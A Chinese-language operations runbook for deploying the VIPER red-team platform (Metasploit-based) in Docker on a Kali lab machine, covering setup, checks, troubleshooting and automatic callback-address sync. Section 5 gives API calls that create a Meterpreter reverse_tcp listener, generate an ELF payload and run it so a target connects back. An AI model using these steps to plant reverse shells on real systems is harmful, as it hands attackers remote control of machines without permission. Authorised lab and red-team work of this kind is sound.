# VIPER 平台部署与运维 Runbook（Kali 192.168.18.129）

> 适用：内网实验机 `192.168.18.129`（Kali Rolling，VMware，DHCP 地址可能随 NAT/桥接切换变化）。
> 目标：VIPER（FunnyWolf/Viper，AI 红队平台）Docker 化部署，Web 任意地址可访问，监听/回连地址随 IP 变化自动适应。
> 参考：[Source: https://www.viperrtp.com/zh/guide/getting_start, 2026]、[Source: https://github.com/FunnyWolf/Viper, 2026]

## 1. 参数区（按需替换）

| 项 | 值 |
| --- | --- |
| 部署目录 | `/root/VIPER`（所有 docker compose 命令必须在此目录执行） |
| 镜像 | `registry.cn-shenzhen.aliyuncs.com/toys/viper:latest` |
| 网络模式 | `network_mode: "host"`（官方推荐；监听端口直接落在宿主机，无需逐端口映射） |
| Web | `https://<本机IP>:60000/`（nginx 自签证书，浏览器需点继续；HTTP 会被 497 跳转 HTTPS） |
| Web 账号 | `root` / `Viper@2028`（每次容器启动按 compose `command` 自动重置为该密码） |
| 监听端口示例 | `4444`、`4447`（msf exploit/multi/handler，绑定 `0.0.0.0`） |
| 回连地址 | 全局配置「回连地址」，初始/当前为 `192.168.18.129` |
| IP 自适应 | `/root/VIPER/autoadapt/lhost_sync.py` + systemd timer `viper-lhost-sync.timer` |

## 2. 前置检查

```bash
docker version                      # ≥24 推荐
df -h /                             # 空闲 ≥5G
sysctl vm.max_map_count             # 建议 262144（elasticsearch 需要）
```

## 3. 部署/启动（幂等）

```bash
export VIPER_DIR=/root/VIPER
mkdir -p $VIPER_DIR && cd $VIPER_DIR
# docker-compose.yml 关键：network_mode: "host"、无 ports 段、command 为 Web 密码
#   services.viper.image / container_name: viper-c / privileged: true / restart: always
#   volumes: loot db module log nginxconfig -> /root/.msf4/loot、/root/viper/Docker/{db,module,log,nginxconfig}
#           elasticsearch -> /var/lib/elasticsearch
docker compose up -d                # 首次约 15~30s 完成初始化（redis/uvicorn/puma(msfrpcd)/nginx）
docker compose ps
```

停止/重建：`docker compose down` / `docker compose up -d --force-recreate`。

## 4. 验证

```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://127.0.0.1:60000/        # 期望 200
ss -tlnp | grep -E '60000|<LPORT>'                                       # Web 与监听均在宿主机直听
tail -40 /root/VIPER/log/viper.log                                       # 出现 "[+] viper startup completed"
docker exec viper-c bash -c 'ls /root/.msf4/loot'                        # payload 产物落盘处
```

## 5. 监听与回连（API 速查）

认证：`Authorization: Token <DRF token>`；容器重建/改密后旧 token 被清空，重签：

```bash
TOKEN=$(docker exec viper-c bash -lc "cd /root/viper && python3 manage.py shell -c \"from rest_framework.authtoken.models import Token;from django.contrib.auth.models import User;u=User.objects.get(username='root');print(Token.objects.get_or_create(user=u)[0].key)\"" | grep -oE '[0-9a-f]{40}' | tail -1)
```

创建监听（**body 必须以 `opts` 包裹**，否则视图层取参为 None 报 500）：

```bash
curl -sk -X POST https://127.0.0.1:60000/api/v1/msgrpc/handler/ \
  -H "Authorization: Token $TOKEN" -H 'Content-Type: application/json' \
  -d '{"opts":{"PAYLOAD":"linux/x64/meterpreter/reverse_tcp","LHOST":"<本机IP>","LPORT":4447,"HandlerName":"revtcp_4447"}}'
# 期望 code 201「新建监听成功」，随后 ss -tlnp 可见 0.0.0.0:4447
```

生成 PE/ELF（`mname` + 完整 opts，响应为 `application/octet-stream` 的 ELF 文件流）：

```bash
# opts 需取监听完整配置并补 "Format":"AUTO"；示例字段见 UI「监听载荷→生成PE/ELF」请求体
curl -sk -X POST https://127.0.0.1:60000/api/v1/msgrpc/payload/ \
  -H "Authorization: Token $TOKEN" -H 'Content-Type: application/json' \
  -d '{"mname":"linux/x64/meterpreter/reverse_tcp","opts":{...完整监听配置...,"Format":"AUTO"}}' -o revtcp_4447.elf
chmod +x revtcp_4447.elf && ./revtcp_4447.elf    # 目标执行后即回连上线
```

设置/读取全局回连地址：

```bash
curl -sk -X POST https://127.0.0.1:60000/api/v1/core/setting/ -H "Authorization: Token $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"kind":"common","tag":"default","setting":{"lhost":"<新IP>","nuclei_rate_limit":1000,"nuclei_levels":["high","critical"]}}'
# 成功码 215「设置通用配置成功」；GET /api/v1/core/setting/?kind=lhost 校验
```

## 6. DHCP/NAT↔桥接切换的自适应

- Web 侧：host 网络 + 0.0.0.0 监听，IP 变化后用新 IP 即可访问，无需改动。
- 回连侧：监听绑定 `0.0.0.0` 不受影响；**payload 内嵌的 LHOST 在生成时确定**，因此保证「生成时 lhost 正确」即可。
- 已实现自动化：systemd timer `viper-lhost-sync.timer`（每 60s）运行 `/root/VIPER/autoadapt/lhost_sync.py`：检测主网卡 IP → 与 `.current_lhost` 比较 → 变化时经 API 更新全局回连地址并校验、写日志 `lhost_sync.log`。
- 切换网络后：稍等 ≤60s 自动生效；如需立即生效手工执行一次 `python3 /root/VIPER/autoadapt/lhost_sync.py`；随后在 UI 重新「生成PE/ELF」即带新地址。
- 旧 payload/监听行显示的 LHOST 为历史值，属预期；必要时新建监听。

## 7. 排障

| 现象 | 原因 / 处理 |
| --- | --- |
| Web 打不开/连接拒绝 | 确认容器 `Up` 且 nginx 在宿主 `0.0.0.0:60000`（`ss -tlnp`）；compose 勿加 ports 段配 host 模式 |
| 访问 Web 报证书警告 | 自签证书（`/root/VIPER/nginxconfig/server.crt`），浏览器手动继续即可 |
| 建监听接口 500 `'NoneType' object has no attribute 'get'` | body 未用 `opts` 包裹；或「回连地址」为空（先到平台设置→通用配置保存） |
| 生成载荷 500 | opts 缺 `mname`/`Format`/完整字段；参照 UI 请求体 |
| token 失效 `Incorrect authentication credentials` | 容器重启后 `change_password` 会清空 token，按第 5 节重签 |
| payload 列表接口 500（`PayloadView ... queryset`） | 该镜像版本视图缺陷，不影响监听/生成/会话，忽略 |
| 切网后旧 payload 不回连 | payload 内嵌旧 LHOST，重新生成即可；确认 `lhost_sync.log` 已记录更新 |

## 8. 安全边界

- 仅限授权实验环境使用；监听端口与 Web 暴露于 `0.0.0.0`，请勿置于不可信网络。
- Web 密码每次启动重置为 compose `command` 值，请按需修改并同步本文件。
- 生成物（payload/session/日志）为实验数据，勿外发。
